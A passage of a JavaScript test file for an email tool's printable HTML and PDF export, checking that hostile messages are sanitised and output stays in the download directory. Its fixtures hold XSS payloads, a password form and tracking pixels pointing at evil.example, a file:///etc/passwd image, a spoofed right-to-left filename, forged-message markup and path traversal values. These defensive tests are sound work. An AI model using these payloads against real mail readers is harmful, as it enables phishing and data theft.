import test from "node:test";
import assert from "node:assert/strict";
import { spawn } from "node:child_process";
import { existsSync } from "node:fs";
import { lstat, mkdir, mkdtemp, readdir, readFile, rm, stat, symlink } from "node:fs/promises";
import { tmpdir } from "node:os";
import { dirname, join } from "node:path";
import { fileURLToPath } from "node:url";
import { Client } from "@modelcontextprotocol/sdk/client/index.js";
import { InMemoryTransport } from "@modelcontextprotocol/sdk/inMemory.js";
import { simpleParser } from "mailparser";
import { buildConfigFromEnv, createServer } from "../dist/index.js";
import { parseCliArgs, commandHelpText } from "../dist/cli.js";
import { findPdfBrowser, pdfBrowserCandidates, renderPdf } from "../dist/utils/html-pdf.js";
import { renderPrintableHtml } from "../dist/utils/mail-print.js";
import { assemblePrintableThread, excludedFolderKind } from "../dist/utils/thread-print.js";
import { createEmailId, slugifyAccountAddress } from "../dist/utils/helpers.js";
import { attachmentDirName } from "../dist/services/simple-imap-service.js";
import { closeTrackedIndexes } from "./helpers/close-indexes.mjs";

const FAKE_BROWSER = fileURLToPath(new URL("./helpers/fake-pdf-browser.mjs", import.meta.url));
const PNG = "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==";

const HOSTILE_HTML = `<html><head><title>head title</title><meta http-equiv="refresh" content="0;url=https://evil.example/m">
<base href="https://evil.example/"><link rel="stylesheet" href="https://evil.example/a.css">
<style>@import url(https://evil.example/i.css); body{background:url(https://evil.example/bg)}</style></head>
<body onload="steal()"><script>alert("pwn")</script><p onclick="steal()" style="color:red;background:url(https://evil.example/c);margin-top:-900px;margin:0 0 -800px;vertical-align:900px;position:fixed">Zażółć gęślą jaźń</p>
<form action="https://evil.example/f"><input name="password"><button>Send</button></form>
<iframe src="https://evil.example/frame"></iframe><object data="https://evil.example/o"></object><embed src="https://evil.example/e">
<img src="https://evil.example/pixel.gif"><img src="//evil.example/rel.gif"><img src=" data:image/svg+xml;base64,PHN2Zz4=">
<img src="file:///etc/passwd"><img srcset="https://evil.example/set 1x"><video src="https://evil.example/v"></video>
<svg><image href="https://evil.example/svg"/></svg><div style="font-family:x;width:expression(alert(1))">d</div>
<table background="https://evil.example/tb"><tr><td>cell</td></tr></table>
<a href="javascript:alert(1)">js</a><a href="/relative">rel</a><a href="https://example.com/ok">ok link</a>
<img src="cid:logo@x" alt="logo"></body></html>`;

function hostileSource() {
  return Buffer.from([
    'From: "<img src=x onerror=alert(1)>" <alice@example.com>',
    "To: owner@example.com",
    'Cc: "Carol \\"C\\"" <carol@example.com>',
    "Date: Tue, 3 Mar 2026 10:15:00 +0000",
    "Subject: =?utf-8?B?" + Buffer.from("</title><script>alert(2)</script> Zażółć").toString("base64") + "?=",
    "Message-ID: <hostile@example.com>",
    "MIME-Version: 1.0",
    'Content-Type: multipart/mixed; boundary="mix"',
    "",
    "--mix",
    "Content-Type: text/html; charset=utf-8",
    "",
    HOSTILE_HTML,
    "--mix",
    "Content-Type: image/png",
    "Content-Transfer-Encoding: base64",
    "Content-ID: <logo@x>",
    'Content-Disposition: inline; filename="logo.png"',
    "",
    PNG,
    "--mix",
    "Content-Type: application/octet-stream",
    "Content-Disposition: attachment; filename*=utf-8''%3Cb%3Eevil%E2%80%AEfdp.exe",
    "",
    "x".repeat(2048),
    "--mix--",
    "",
  ].join("\r\n"));
}

const plainSource = (subject, body, extra = []) =>
  Buffer.from(["From: bob@example.com", "To: owner@example.com", `Subject: ${subject}`, ...extra, "Content-Type: text/plain; charset=utf-8", "", body].join("\r\n"));

test("the printable page keeps the text and drops everything that could run, load or submit", async () => {
  const html = renderPrintableHtml([{ parsed: await simpleParser(hostileSource()) }]);

  assert.match(html, /<meta http-equiv="Content-Security-Policy" content="default-src 'none'; style-src 'unsafe-inline'; img-src data:; form-action 'none'; base-uri 'none'">/);
  assert.equal((html.match(/<meta /g) ?? []).length, 2, "only charset and CSP");
  for (const banned of [/<script/i, /<form/i, /<input/i, /<button/i, /<iframe/i, /<object/i, /<embed/i, /<link/i, /<base/i, /<svg/i, /<video/i,
    /evil\.example/, /<[^>]*\son[a-z]+\s*=/i, /javascript:/i, /url\(/i, /expression\(/i, /@import/i, /file:/i, /srcset/i, /href="\/relative"/, /head title/, /position:/, /margin[^;"]*:[^;"]*-\d/, /vertical-align:\s*\d/]) {
    assert.doesNotMatch(html, banned);
  }
  assert.ok(html.includes("Zażółć gęślą jaźń"));
  assert.ok(html.includes('href="https://example.com/ok"'));
  assert.ok(html.includes(`src="data:image/png;base64,${PNG}"`), "the cid image is embedded");
  assert.equal((html.match(/<img /g) ?? []).length, 1, "every other image is gone");
  // Headers and file names are text, whatever they contain.
  assert.ok(html.includes("&lt;img src=x onerror=alert(1)&gt;"));
  assert.ok(html.includes("&lt;/title&gt;&lt;script&gt;alert(2)&lt;/script&gt; Zażółć"));
  assert.ok(html.includes("<li>&lt;b&gt;evilfdp.exe (2.0 KB)</li>"), "name escaped, direction override dropped");
  assert.match(html, /<th>Date<\/th><td>2026-03-0[34] \d\d:\d\d \(UTC[+-]\d\d:\d\d\)<\/td>/);
  assert.match(html, /<th>Cc<\/th>/);
});

test("a plain-text message is escaped, and several messages are separated by page breaks", async () => {
  const html = renderPrintableHtml([
    { parsed: await simpleParser(plainSource("one", "<script>x</script> & zażółć")), internalDate: new Date("2026-01-02T03:04:00Z") },
    { parsed: await simpleParser(plainSource("two", "second")) },
  ]);
  assert.ok(html.includes("&lt;script&gt;x&lt;/script&gt; &amp; zażółć"));
  assert.equal((html.match(/<article class="message">/g) ?? []).length, 2);
  assert.match(html, /\.message \+ \.message \{ break-before: page;/);
  assert.ok(html.indexOf(">one<") < html.indexOf(">two<"));
  assert.match(html, /<th>Date<\/th><td>2026-01-0[12] /, "the received time stands in for a missing Date header");
  assert.doesNotMatch(html, /<th>Cc<\/th>/);
});

function address(dataDir, name) {
  const server = { host: "127.0.0.1", port: 9, secure: false, username: name, password: "x" };
  return { address: name, slug: slugifyAccountAddress(name), imap: server, smtp: server, dataDir };
}

// A server with no Bridge behind it: the raw sources come from `sources`, keyed by email id.
async function withServer(fn, { runtime = {}, names = ["owner@example.com"] } = {}) {
  const root = await mkdtemp(join(tmpdir(), "printable-export-"));
  const downloads = join(root, "downloads");
  const accounts = names.map((name, index) => address(join(root, `data${index}`), name));
  const { server, accountManager } = createServer({
    smtp: accounts[0].smtp, imap: accounts[0].imap, dataDir: accounts[0].dataDir, debug: false, cacheEnabled: true,
    analyticsEnabled: true, autoSync: false, syncInterval: 5, accounts,
    runtime: { readOnly: true, allowSend: false, allowRemoteDraftSync: false, allowedActions: [], startupSync: false,
      autoSyncFolder: "INBOX", autoSyncFull: false, autoSyncLimitPerFolder: 25, idleWatchEnabled: false, idleMaxSeconds: 30,
      confirmDestructive: false, allowEmptyFolder: false, restrictOutboundToSelf: false, maxInlineBytes: 40960, opDelayMs: 0,
      allowFileDownloadDir: downloads, ...runtime },
  }, { startBackgroundSync: false });
  const bundles = accountManager.all();
  const sources = new Map();
  const fetched = [];
  for (const bundle of bundles) {
    bundle.localIndexService.getFreshness = async () => ({ storedMessageCount: 1, isStale: false });
    bundle.localIndexService.getSyncCheckpointMap = async () => ({ INBOX: { folder: "INBOX", uidNext: 2, total: 1 } });
    bundle.imapService.getFolderStats = async () => { throw new Error("no bridge"); };
    bundle.imapService.fetchRawMessage = async (id) => {
      fetched.push(id);
      if (!sources.has(id)) throw new Error(`Email not found for id ${id}`);
      return { source: sources.get(id) };
    };
  }
  const client = new Client({ name: "t", version: "0" });
  const [a, b] = InMemoryTransport.createLinkedPair();
  await Promise.all([server.connect(b), client.connect(a)]);
  const call = async (args) => {
    try {
      const result = await client.callTool({ name: "export_email", arguments: args });
      const text = result.content.map((part) => part.text ?? "").join("\n");
      return { error: result.isError === true, text, json: result.isError ? undefined : JSON.parse(result.content[0].text) };
    } catch (error) {
      return { error: true, text: String(error?.message ?? error) };
    }
  };
  try {
    await fn({ call, bundles, sources, fetched, downloads, root });
  } finally {
    await client.close();
    await server.close();
    await closeTrackedIndexes();
    await rm(root, { recursive: true, force: true, maxRetries: 10, retryDelay: 100 });
  }
}

test("export_email format html writes an owner-only page into the download directory, also in read-only mode", async () => {
  await withServer(async ({ call, sources, downloads }) => {
    sources.set("INBOX::1", hostileSource());
    const result = await call({ emailId: "INBOX::1", format: "html" });
    assert.equal(result.error, false, result.text);
    assert.equal(result.json.format, "html");
    assert.equal(result.json.messageCount, 1);
    assert.ok(result.json.outputPath.startsWith(downloads) && result.json.outputPath.endsWith(".html"), result.json.outputPath);
    assert.ok((await readFile(result.json.outputPath, "utf8")).includes("Zażółć gęślą jaźń"));
    if (process.platform !== "win32") assert.equal((await stat(result.json.outputPath)).mode & 0o777, 0o600);
  });
});

test("export_email without format still writes the raw source, byte for byte", async () => {
  await withServer(async ({ call, sources }) => {
    sources.set("INBOX::1", hostileSource());
    const result = await call({ emailId: "INBOX::1" });
    assert.equal(result.error, false, result.text);
    assert.deepEqual(Object.keys(result.json).sort(), ["emailId", "outputPath"]);
    assert.ok(result.json.outputPath.endsWith(".eml"));
    assert.deepEqual(await readFile(result.json.outputPath), hostileSource());
  });
});

test("export_email refuses a bad format, thread with eml and a destination outside the download directory before fetching", async () => {
  await withServer(async ({ call, fetched, root }) => {
    assert.match((await call({ emailId: "INBOX::1", format: "docx" })).text, /format must be/);
    assert.match((await call({ emailId: "INBOX::1", thread: true })).text, /thread needs format/);
    for (const format of ["html", "pdf"]) {
      const outside = await call({ emailId: "INBOX::1", format, outputPath: join(root, "outside.out") });
      assert.match(outside.text, /escapes the allowed directory/);
      const traversal = await call({ emailId: "INBOX::1", format, outputPath: "../outside.out" });
      assert.match(traversal.text, /escapes the allowed directory/);
    }
    assert.deepEqual(fetched, []);
  });
});

const indexed = (uid, overrides = {}) => {
  const date = new Date(Date.UTC(2026, 0, uid, 12)).toISOString();
  return { id: `INBOX::${uid}`, folder: "INBOX", uid, seq: uid, messageId: `<m${uid}@example.com>`, subject: "Plan",
    from: [{ address: "bob@example.com" }], to: [{ address: "owner@example.com" }], cc: [], bcc: [], replyTo: [],
    date, internalDate: date, isRead: true, isStarred: false, flags: [], preview: "", hasAttachments: false, attachments: [], labels: [], ...overrides };
};
const seed = (bundle, emails) => bundle.localIndexService.recordSnapshot({
  syncedAt: new Date().toISOString(),
  folders: [{ path: "INBOX", name: "INBOX", delimiter: "/", specialUse: "\\Inbox", listed: true, subscribed: true, flags: [], messages: emails.length, unseen: 0 }],
  folderStats: [{ folder: "INBOX", fetched: emails.length, total: emails.length, strategy: "recent" }],
  emails,
});

test("export_email thread: true puts the whole conversation in date order, for the account the id names", async () => {
  await withServer(async ({ call, bundles, sources }) => {
    const [, work] = bundles;
    const replyTo = { threadId: "t1" };
    await seed(work, [indexed(3, replyTo), indexed(1, replyTo), indexed(2, replyTo), indexed(4, { subject: "Unrelated" })]);
    for (const uid of [1, 2, 3]) sources.set(`INBOX::${uid}`, plainSource("Plan", `body number ${uid}`, [`Message-ID: <m${uid}@example.com>`]));
    const result = await call({ emailId: `${work.account.slug}::INBOX::2`, format: "html", thread: true });
    assert.equal(result.error, false, result.text);
    assert.equal(result.json.messageCount, 3);
    assert.equal(result.json.emailId, `${work.account.slug}::INBOX::2`);
    assert.match(result.json.outputPath, /_thread\.html$/);
    const html = await readFile(result.json.outputPath, "utf8");
    assert.deepEqual([...html.matchAll(/body number (\d)/g)].map((match) => match[1]), ["1", "2", "3"]);
  }, { names: ["owner@example.com", "work@example.com"] });
});

test("export_email thread: true fails clearly when the message is not indexed", async () => {
  await withServer(async ({ call, bundles, sources }) => {
    await seed(bundles[0], [indexed(1)]);
    sources.set("INBOX::9", plainSource("x", "y", ["Message-ID: <m9@example.com>"]));
    const result = await call({ emailId: "INBOX::9", format: "html", thread: true });
    assert.match(result.text, /not in the local index/);
  });
});

function fakeSpawn(mode, seen = []) {
  return (command, args, options) => {
    seen.push({ command, args, options });
    return spawn(process.execPath, [FAKE_BROWSER, mode, ...args], options);
  };
}
const inputOf = (args) => fileURLToPath(args.at(-1));

test("PDF: the browser is started without a shell, isolated and offline, and its temporary files are removed", async () => {
  const seen = [];
  const pdf = await renderPdf("<p>zażółć</p>", "/some/browser", { spawn: fakeSpawn("ok", seen) });
  assert.ok(pdf.toString("utf8").startsWith("%PDF-") && pdf.toString("utf8").includes("zażółć"));
  const [{ command, args, options }] = seen;
  assert.equal(command, "/some/browser");
  assert.ok(!options.shell);
  assert.equal(options.stdio[1], "ignore", "nothing reaches the MCP protocol's stdout");
  for (const flag of ["--headless", "--incognito", "--host-resolver-rules=MAP * ~NOTFOUND", "--proxy-bypass-list=<-loopback>"]) assert.ok(args.includes(flag), flag);
  assert.ok(!args.includes("--no-sandbox"));
  assert.ok(args.some((arg) => arg.startsWith("--user-data-dir=")));
  assert.ok(!existsSync(dirname(inputOf(args))), "temporary directory removed");
});

test("PDF: a failing, hanging, silent or junk-producing browser is an error that suggests html", async () => {
  for (const [mode, expected, timeoutMs] of [["fail", /exit code 3: fake browser: cannot render/], ["junk", /without creating a PDF/], ["none", /without creating a PDF/], ["hang", /longer than/, 500]]) {
    const seen = [];
    await assert.rejects(renderPdf("<p>x</p>", "browser", { spawn: fakeSpawn(mode, seen), timeoutMs }), (error) => {
      assert.match(error.message, expected, mode);
      assert.match(error.message, /format "html"/, mode);
      return true;
    });
    assert.ok(!existsSync(dirname(inputOf(seen[0].args))), `${mode}: temporary directory removed`);
  }
  await assert.rejects(renderPdf("<p>x</p>", join(tmpdir(), "no-such-browser")), /could not be started.*format "html"/s);
});

test("PDF: the override wins, a wrong one is not silently replaced, and no browser is a clear error", () => {
  assert.equal(findPdfBrowser(process.execPath, []), process.execPath);
  assert.equal(findPdfBrowser(undefined, ["/nowhere/a", process.execPath]), process.execPath);
  // A missing file, a bare or relative name and a directory are all refused, even when the name would resolve.
  for (const wrong of [join(tmpdir(), "no-such-browser"), "node", "./package.json", tmpdir()]) {
    assert.throws(() => findPdfBrowser(wrong, [process.execPath]), /PROTONMAIL_PDF_BROWSER must be the absolute path.*format "html"/, wrong);
  }
  assert.throws(() => findPdfBrowser(undefined, ["package.json", tmpdir()]), /No Chrome/);
  assert.throws(() => findPdfBrowser(undefined, ["/nowhere/a"]), /No Chrome, Chromium, Edge or Brave.*format "html"/);
  assert.ok(pdfBrowserCandidates("darwin", {}, "/Users/x").includes("/Applications/Google Chrome.app/Contents/MacOS/Google Chrome"));
  assert.ok(pdfBrowserCandidates("linux", {}, "/home/x").includes("/usr/bin/chromium"));
  assert.ok(pdfBrowserCandidates("win32", { PROGRAMFILES: "C:\\Program Files" }, "C:\\Users\\x").includes("C:\\Program Files\\Microsoft\\Edge\\Application\\msedge.exe"));
});

test("export_email format pdf writes the browser's PDF; a failure writes nothing", async () => {
  await withServer(async ({ call, bundles, sources, downloads }) => {
    sources.set("INBOX::1", hostileSource());
    bundles[0].imapService.pdfRenderDeps = { spawn: fakeSpawn("fail") };
    const failed = await call({ emailId: "INBOX::1", format: "pdf" });
    assert.equal(failed.error, true);
    assert.match(failed.text, /format "html"/);
    assert.deepEqual(await readdir(downloads, { recursive: true }).catch(() => []), [], "nothing was written");

    bundles[0].imapService.pdfRenderDeps = { spawn: fakeSpawn("ok") };
    const result = await call({ emailId: "INBOX::1", format: "pdf" });
    assert.equal(result.error, false, result.text);
    assert.ok(result.json.outputPath.endsWith(".pdf"));
    assert.ok((await readFile(result.json.outputPath, "utf8")).startsWith("%PDF-"));
    if (process.platform !== "win32") assert.equal((await stat(result.json.outputPath)).mode & 0o777, 0o600);
  }, { runtime: { pdfBrowser: process.execPath } });
});

test("export_email format pdf with a browser that does not exist fails before fetching", async () => {
  await withServer(async ({ call, fetched }) => {
    const result = await call({ emailId: "INBOX::1", format: "pdf" });
    assert.match(result.text, /PROTONMAIL_PDF_BROWSER.*format "html"/s);
    assert.deepEqual(fetched, []);
  }, { runtime: { pdfBrowser: join(tmpdir(), "no-such-browser") } });
});

test("the export-email command takes --format and --thread", () => {
  const parsed = parseCliArgs(["export-email", "--thread", "INBOX::1", "--format", "pdf"]);
  assert.deepEqual(parsed.positionals, ["INBOX::1"]);
  assert.equal(parsed.flags.thread, true);
  assert.equal(parsed.flags.format, "pdf");
  assert.match(commandHelpText("export-email"), /--format.*--thread/);
});

const htmlSource = (html, headers = []) =>
  Buffer.from(["From: bob@example.com", "To: owner@example.com", "Subject: Plan", ...headers, "MIME-Version: 1.0", "Content-Type: text/html; charset=utf-8", "", html].join("\r\n"));
const bodiesOf = (page) => [...page.matchAll(/<div class="mail-body">\n([\s\S]*?)\n<\/div>\n(?=<section|<\/article>)/g)].map((match) => match[1]);

test("a body cannot stage a second message: it stays framed, unnumbered and without large spacers", async () => {
  const forged = `<p>See you.</p><div style="height:232mm"></div><div style="margin-top:900px;padding-top:900px;margin:900px 0;line-height:90;border-top:900px solid white;width:1px">x</div>
</div></article><article class="message"><p class="position">Message 2 of 2.</p><table class="headers"><tr><th style="padding:0 12px 2px 0">From</th><td>owner@example.com</td></tr></table>
<div class="mail-body" style="border-left:0">I agree to pay.</div>`;
  const page = renderPrintableHtml([{ parsed: await simpleParser(htmlSource(forged)), folders: ["INBOX"] }]);
  assert.equal((page.match(/<article /g) ?? []).length, 1);
  assert.equal((page.match(/class="position"/g) ?? []).length, 1);
  assert.match(page, /<p class="position">Message 1 of 1\./);
  assert.match(page, /<th>Folder<\/th><td>INBOX<\/td>/);
  const [body] = bodiesOf(page);
  assert.ok(body.includes("I agree to pay."), "the forged part is inside the framed body");
  assert.doesNotMatch(body, /class=|height|width|900|margin|padding/);
  assert.match(page, /\.mail-body \{[^}]*overflow: clip;[^}]*border-left: 3pt solid #000;/);
});

test("print output cannot be made invisible, and shows where links go", async () => {
  const sneaky = `<p style="color:#fff;background-color:#000;font-size:0;font-family:Wingdings">a</p><p style="color: white !important; font-size: 1px !important">b</p>
<div style="line-height:0;margin-left:100000px;text-indent:-9999px;padding-left:99999px">c</div><span style="margin-top:4px !important;text-align:center!/**/important">d</span>
<font color="white">e</font><a href="https://evil.example/pay" style="color:#fff">https://bank.example</a>`;
  const page = renderPrintableHtml([{ parsed: await simpleParser(htmlSource(sneaky)) }]);
  const [body] = bodiesOf(page);
  assert.doesNotMatch(body, /color|font-size|font-family|line-height|margin-left|text-indent|padding-left|important|!/);
  assert.match(body, /<span style="margin-top:4px;text-align:center">d<\/span>/);
  assert.match(page, /\.mail-body, \.mail-body \* \{ color: #000 !important;/);
  assert.match(page, /\.mail-body a\[href\]::after \{ content: " \[" attr\(href\) "\]";/);
});

test("excluded folders are recognised by role and spelling, and a label is never one", () => {
  assert.equal(excludedFolderKind("Whatever", "\\Junk"), "Spam");
  for (const [folder, kind] of [["Trash", "Trash"], ["INBOX.Trash", "Trash"], ["Deleted Messages", "Trash"], ["spam", "Spam"], ["Junk", "Spam"], ["Drafts", "Drafts"]]) {
    assert.equal(excludedFolderKind(folder), kind, folder);
  }
  for (const folder of ["INBOX", "Sent", "Archive", "All Mail", "Labels/Trash", "Folders/Spam"]) assert.equal(excludedFolderKind(folder), undefined, folder);
});

const root = "<root@example.com>";
const reply = [`In-Reply-To: ${root}`, `References: ${root}`];

test("a printed conversation leaves junk folders out, prints every differing copy and says what is missing", async () => {
  await withServer(async ({ call, bundles, sources }) => {
    const folders = [["INBOX", "\\Inbox"], ["Sent", "\\Sent"], ["Drafts", "\\Drafts"], ["Spam", "\\Junk"], ["Trash", "\\Trash"], ["All Mail", "\\All"]];
    const rows = [];
    const add = (folder, uid, day, messageId, body, headers = reply) => {
      const id = `${encodeURIComponent(folder)}::${uid}`;
      rows.push(indexed(day, { id, folder, uid, seq: uid, messageId, ...(headers.length ? { inReplyTo: root, references: [root] } : {}), threadId: "t1" }));
      if (body !== null) sources.set(id, plainSource("Plan", body, [`Message-ID: ${messageId}`, ...headers]));
      return id;
    };
    add("INBOX", 1, 1, root, "the root", []);
    add("All Mail", 101, 1, root, "the root", []);
    add("INBOX", 2, 2, "<m2@example.com>", "genuine second");
    add("INBOX", 3, 2, "<m2@example.com>", "forged second");
    add("Drafts", 4, 3, "<draft@example.com>", "an unsent draft");
    add("Spam", 5, 4, "<spam@example.com>", "spam reply");
    add("All Mail", 105, 4, "<spam@example.com>", "spam reply");
    const requested = add("Trash", 6, 5, "<m6@example.com>", "requested from the trash");
    add("Trash", 7, 5, "<m7@example.com>", "another trashed one");
    add("INBOX", 8, 6, "<stranger@example.com>", "same subject only", []);
    add("INBOX", 9, 7, "<gone@example.com>", null);
    await bundles[0].localIndexService.recordSnapshot({
      syncedAt: new Date().toISOString(),
      folders: folders.map(([path, specialUse]) => ({ path, name: path, delimiter: "/", specialUse, listed: true, subscribed: true, flags: [], messages: 1, unseen: 0 })),
      folderStats: folders.map(([folder]) => ({ folder, fetched: 1, total: 1, strategy: "recent" })),
      emails: rows,
    });

    const result = await call({ emailId: requested, format: "html", thread: true });
    assert.equal(result.error, false, result.text);
    const page = await readFile(result.json.outputPath, "utf8");
    const printed = bodiesOf(page).map((body) => body.replace(/<[^>]+>/g, "").trim());
    assert.deepEqual([...printed].sort(), ["forged second", "genuine second", "requested from the trash", "same subject only", "the root"]);
    assert.equal(printed[0], "the root");
    assert.equal(printed.at(-1), "same subject only");
    assert.equal(result.json.messageCount, 5);
    assert.match(page, /<th>Folder<\/th><td>INBOX, All Mail<\/td>/);
    assert.match(page, /<th>Folder<\/th><td>Trash<\/td>/);
    assert.equal((page.match(/Another copy with the same Message-ID/g) ?? []).length, 2);
    assert.equal((page.match(/No In-Reply-To or References header connects/g) ?? []).length, 1);
    assert.match(page, /<p class="position">Message 5 of 5\./);
    const [leftOut, failed] = result.json.notes;
    assert.match(leftOut, /1 in Drafts/);
    assert.match(leftOut, /1 in Spam/);
    assert.match(leftOut, /1 in Trash/);
    assert.match(failed, /could not be loaded.*: 1\.$/);
    assert.ok(page.indexOf('<div class="notice">') < page.indexOf("<article"));
  });
});

test("a printed conversation is capped by count, printed size and reads, keeps the requested message and the newest, and says so", async () => {
  const load = async (name) => ({ parsed: await simpleParser(plainSource("Plan", name.repeat(100), [`Message-ID: <${name}@example.com>`])), folders: ["INBOX"] });
  const candidates = ["a", "b", "c", "d"].map((name) => ({ copies: [{ emailId: name, folder: "INBOX", virtual: false }] }));
  for (const limits of [{ messages: 3, bytes: 1e6, reads: 200 }, { messages: 50, bytes: 310, reads: 200 }, { messages: 50, bytes: 1e6, reads: 2 }]) {
    const { messages, notices } = await assemblePrintableThread("a", await load("a"), candidates, load, { limits });
    const expected = limits.reads === 2 ? ["a", "d"] : ["a", "c", "d"];
    assert.deepEqual(messages.map((message) => message.parsed.text.trim()[0]), expected, JSON.stringify(limits));
    assert.match(notices.join(" "), new RegExp(`Cut short: ${candidates.length - expected.length} more .* ${limits.messages} messages, \\d+ MB of printed text and images, and ${limits.reads} copies read`));
  }
});

test("attachments are not printed, so they do not count against the size limit", async () => {
  const withAttachment = (name) => Buffer.from([
    `Message-ID: <${name}@example.com>`, "From: bob@example.com", "MIME-Version: 1.0", 'Content-Type: multipart/mixed; boundary="mix"', "",
    "--mix", "Content-Type: text/plain", "", name, "--mix", "Content-Type: application/octet-stream",
    'Content-Disposition: attachment; filename="big.bin"', "", "x".repeat(5000), "--mix--", "",
  ].join("\r\n"));
  const load = async (name) => ({ parsed: await simpleParser(withAttachment(name)), folders: ["INBOX"] });
  const candidates = ["a", "b", "c"].map((name) => ({ copies: [{ emailId: name, folder: "INBOX", virtual: false }] }));
  const { messages, notices } = await assemblePrintableThread("a", await load("a"), candidates, load, { limits: { messages: 50, bytes: 100, reads: 200 } });
  assert.equal(messages.length, 3);
  assert.deepEqual(notices, []);
});

test("a message seen only through All Mail or a label is looked up in the real folders, and marked when none has it", async () => {
  await withServer(async ({ call, bundles, sources }) => {
    const rows = [];
    const source = (messageId, body) => plainSource("Plan", body, [`Message-ID: ${messageId}`, ...reply]);
    const view = (folder, uid, day, body) => {
      const id = createEmailId(folder, uid);
      const messageId = `<v${day}@example.com>`;
      rows.push(indexed(day, { id, folder, uid, seq: uid, messageId, inReplyTo: root, references: [root], threadId: "t1" }));
      sources.set(id, source(messageId, body));
      return id;
    };
    const requested = view("All Mail", 101, 1, "requested, really trashed");
    view("All Mail", 102, 2, "spam seen in All Mail");
    view("All Mail", 103, 3, "archived");
    view("All Mail", 104, 4, "found nowhere");
    view("Labels/Work", 105, 5, "a draft with a label");
    await bundles[0].localIndexService.recordSnapshot({
      syncedAt: new Date().toISOString(),
      folders: [["All Mail", "\\All"], ["Labels/Work"]].map(([path, specialUse]) => ({ path, name: path, delimiter: "/", specialUse, listed: true, subscribed: true, flags: [], messages: 1, unseen: 0 })),
      folderStats: ["All Mail", "Labels/Work"].map((folder) => ({ folder, fetched: 1, total: 1, strategy: "recent" })),
      emails: rows,
    });

    // What the server really holds. None of these folders is in the index. Day 4 has only a differing copy in Trash.
    const mailboxes = { "Trash": { 1: "requested, really trashed", 4: "something else" }, "Spam": { 2: "spam seen in All Mail" }, "Archive": { 3: "archived" }, "Drafts": { 5: "a draft with a label" } };
    for (const [folder, messages] of Object.entries(mailboxes)) {
      for (const [day, body] of Object.entries(messages)) sources.set(createEmailId(folder, Number(day), "7"), source(`<v${day}@example.com>`, body));
    }
    const searched = [];
    const imap = bundles[0].imapService;
    imap.getFolderStructure = async () => [["INBOX", "\\Inbox"], ["Archive", "\\Archive"], ["All Mail", "\\All"], ["Labels/Work"], ["Drafts", "\\Drafts"], ["Spam", "\\Junk"], ["Trash", "\\Trash"]]
      .map(([path, specialUse]) => ({ path, name: path, specialUse, flags: [] }));
    imap.withMailbox = async (folder, readOnly, action) => {
      assert.equal(readOnly, true);
      searched.push(folder);
      if (folder === "INBOX") throw new Error("connection lost");
      return action({ mailbox: { uidValidity: 7n }, search: async ({ header }) => Object.keys(mailboxes[folder] ?? {}).filter((day) => header["Message-ID"] === `<v${day}@example.com>`).map(Number) });
    };

    const result = await call({ emailId: requested, format: "html", thread: true });
    assert.equal(result.error, false, result.text);
    const page = await readFile(result.json.outputPath, "utf8");
    assert.deepEqual(bodiesOf(page).map((body) => body.replace(/<[^>]+>/g, "").trim()), ["requested, really trashed", "archived", "found nowhere"]);
    assert.deepEqual([...page.matchAll(/<th>Folder<\/th><td>([^<]*)<\/td>/g)].map((match) => match[1]), ["Trash, All Mail", "Archive, All Mail", "All Mail"]);
    assert.equal((page.match(/<th>Note<\/th><td>Folder not verified:/g) ?? []).length, 1);
    const [leftOut, unverified] = result.json.notes;
    assert.match(leftOut, /leaves these folders out: 1 in Drafts, 1 in Spam\.$|leaves these folders out: 1 in Spam, 1 in Drafts\.$/);
    assert.doesNotMatch(leftOut, /Trash/, "the requested message is printed, so it is not counted");
    assert.match(unverified, /^Folder not verified for 1 message\(s\)/);
    assert.ok(page.indexOf("Folder not verified for 1") < page.indexOf("<article"));
    assert.deepEqual(searched.filter((folder) => /^(All Mail|Labels\/)/.test(folder)), [], "views are not searched");
    assert.deepEqual(searched.slice(0, 3).sort(), ["Drafts", "Spam", "Trash"], "excluded folders are searched first");
  });
});

test("an indexed Trash copy of the requested message shows as its folder and is not counted as left out", async () => {
  const load = async (id) => ({ parsed: await simpleParser(plainSource("Plan", "same", ["Message-ID: <a@example.com>"])), folders: [id === "view" ? "All Mail" : "Trash"], virtual: id === "view" });
  const candidates = [{ copies: [{ emailId: "view", folder: "All Mail", virtual: true }, { emailId: "bin", folder: "Trash", excluded: "Trash", virtual: false }] }];
  const { messages, notices } = await assemblePrintableThread("view", await load("view"), candidates, load);
  assert.deepEqual(messages.map((message) => message.folders), [["All Mail", "Trash"]]);
  assert.deepEqual(notices, []);
  assert.deepEqual(messages[0].notes, []);
});

test("tables, long words and sender widths cannot push text off the page", async () => {
  const wide = `<table width="3000" style="width:3000px;white-space:nowrap;table-layout:auto"><tr>${'<td width="400" nowrap style="min-width:400px;white-space:nowrap">cell</td>'.repeat(90)}</tr></table>`;
  const page = renderPrintableHtml([{ parsed: await simpleParser(htmlSource(wide)) }]);
  const [body] = bodiesOf(page);
  assert.equal((body.match(/<td>cell<\/td>/g) ?? []).length, 90);
  assert.doesNotMatch(body, /width|nowrap|table-layout/);
  assert.match(page, /\.mail-body table \{ table-layout: fixed; width: 100% !important;/);
  assert.match(page, /\.mail-body :is\(td, th\) \{ overflow-wrap: anywhere; white-space: normal; \}/);
  assert.match(page, /\.mail-body pre, \.plain \{ white-space: pre-wrap;/);
  assert.match(page, /\.mail-body \{[^}]*overflow-wrap: anywhere;/);
});

test("a link target is printed the way a browser reads it, and an unreadable one is dropped", async () => {
  const links = `<a href="https://example.com/\u202Egpj.exe">one</a><a href="https://ex\u0430mple.com/a b">two</a><a href="mailto:bob@example.com?subject=\u2066x">three</a><a href="http://[bad">four</a><a href="https://">five</a>`;
  const page = renderPrintableHtml([{ parsed: await simpleParser(htmlSource(links)) }]);
  const [body] = bodiesOf(page);
  const hrefs = [...body.matchAll(/href="([^"]*)"/g)].map((match) => match[1]);
  assert.equal(hrefs.length, 3);
  assert.equal(hrefs[0], "https://example.com/%E2%80%AEgpj.exe");
  assert.match(hrefs[1], /^https:\/\/xn--[a-z0-9-]+\.com\/a%20b$/);
  assert.equal(hrefs[2], "mailto:bob@example.com?subject=%E2%81%A6x");
  for (const text of ["four", "five"]) assert.ok(body.includes(`<a>${text}</a>`), text);
});

test("a symbolic link planted as the message's default folder cannot take a file outside the download directory", { skip: process.platform === "win32" ? "symlinks need privileges" : false }, async () => {
  await withServer(async ({ call, bundles, sources, downloads, root: base }) => {
    sources.set("INBOX::1", hostileSource());
    const outside = join(base, "outside");
